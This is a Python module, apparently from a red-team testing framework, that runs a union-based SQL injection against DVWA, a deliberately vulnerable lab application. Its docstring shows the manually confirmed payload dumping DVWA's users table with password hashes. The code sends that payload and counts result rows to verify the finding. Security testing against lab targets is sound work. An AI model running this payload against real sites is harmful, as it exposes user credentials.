"""Union-based SQL injection on DVWA's own SQL Injection page (standalone addition; not wired
into the planner's registry).

Confirmed by hand before writing this module (logged in, security=low):

    ?id=1 UNION SELECT user,password FROM users-- -
    -> First name: admin / Surname: admin   (same as plain id=1 -- the payload never escaped
       the query's own quotes, so it was compared as a string, not run as SQL)

    ?id=1' UNION SELECT user,password FROM users-- -   (closing quote first)
    -> SIX result blocks, not one: admin/5f4dcc3b5aa765d61d8327deb882cf99, gordonb/e99a18c42...,
       1337/8d3533d75..., pablo/0d107d09f5..., smithy/5f4dcc3b5aa765d61d8327deb882cf99 --
       every row of the real `users` table, dumped through the `id` field.

The query must already be inside a quoted string (`WHERE user_id = '$id'`) for a bare UNION to
be swallowed as string comparison instead of running -- this module's payload always closes
that quote first (`'`), unlike `sqli_error_based.py`'s payload, which deliberately leaves one
unterminated.

Signal, not a guess at exact stolen values: the number of `<pre>...</pre>` result blocks in the
page. A plain `id=1` always returns at most one row; a working UNION returns one row per real
database row it reaches, so "more than one block came back" is the same kind of stable,
content-shape signal `sqli_generic.py`'s boolean path already uses (`BooleanDiffOracle`'s own
`default_signal` would also catch this from the length difference alone, but counting blocks
states the real claim plainly rather than leaning on `default_signal`'s length bucket).

**Honest limitation:** the payload assumes a 2-column `users`-shaped source table (matching
`user_id`, `first_name`, `last_name` being replaced by exactly two UNION'd columns) -- DVWA's
own documented schema, not a generic guess at an unknown target's column count.
"""

from red.adapters.http import HttpResult, HttpTool
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.boolean_diff import BooleanDiffOracle

DVWA_INTERNAL = "http://172.30.0.60"
SQLI_PATH = "/vulnerabilities/sqli/"
BASELINE_PAYLOAD = "1"
UNION_PAYLOAD = "1' UNION SELECT user,password FROM users-- -"


def _row_count(result: HttpResult) -> int:
    return result.text.count("<pre>ID:")


def _request(http: HttpTool, base_url: str, id_value: str) -> HttpResult:
    return http.request("GET", base_url.rstrip("/") + SQLI_PATH, params={"id": id_value, "Submit": "Submit"})


def judge(union_result: HttpResult, baseline_result: HttpResult) -> tuple:
    """Pure decision: a test can drive it with fixed responses, no network."""
    return BooleanDiffOracle(
        union_result, baseline_result, signal=_row_count,
        requests=[
            {"method": "GET", "path": SQLI_PATH, "note": f"id={UNION_PAYLOAD}"},
            {"method": "GET", "path": SQLI_PATH, "note": f"id={BASELINE_PAYLOAD}"},
        ],
    ).judge()


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="Union-based SQL injection in the id parameter dumps another table",
        cwe_id="CWE-89",
        stride_category="Information Disclosure",
        mitre_technique_id="T1190",
        target=url,
        severity="critical",
    )


def run(http: HttpTool, *, base_url: str = DVWA_INTERNAL) -> VerifiedFinding | None:
    """Live attempt against an already-authenticated session (see `dvwa_auth.py`)."""
    url = base_url.rstrip("/") + SQLI_PATH
    union_result = _request(http, base_url, UNION_PAYLOAD)
    baseline_result = _request(http, base_url, BASELINE_PAYLOAD)
    verdict, proof = judge(union_result, baseline_result)
    return keep(_candidate(url), verdict, proof)
